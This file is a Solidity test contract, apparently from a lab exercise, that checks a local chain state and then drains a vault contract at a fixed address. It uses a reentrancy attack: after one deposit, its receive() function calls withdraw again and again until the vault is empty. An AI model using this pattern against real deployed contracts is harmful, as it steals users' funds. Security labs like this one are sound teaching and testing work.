// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.20;

interface Vault {
    function balanceOf(address owner) external view returns (uint256);
    function deposit() external payable;
    function withdraw() external;
}

/// The contract of this address stands in the saved state, not in this project.
/// Its source is ../forge-vault-reentrancy/src/Vault.sol.
contract LiveVaultTest {
    Vault constant VAULT = Vault(0x5FbDB2315678afecb367f032d93F642f64180aa3);

    function testStateIsTheExpectedOne() public view {
        require(block.chainid == 31337, "another chain");
        require(address(VAULT).code.length > 0, "no contract");
        require(address(VAULT).balance == 10 ether, "another balance");
    }

    function testDrainsTheLiveVault() public {
        uint256 before = address(this).balance;
        VAULT.deposit{value: 1 ether}();
        VAULT.withdraw();
        require(address(VAULT).balance == 0, "the vault kept money");
        require(address(this).balance == before + 10 ether, "no gain");
    }

    receive() external payable {
        if (msg.value > 0 && address(VAULT).balance >= msg.value) VAULT.withdraw();
    }
}
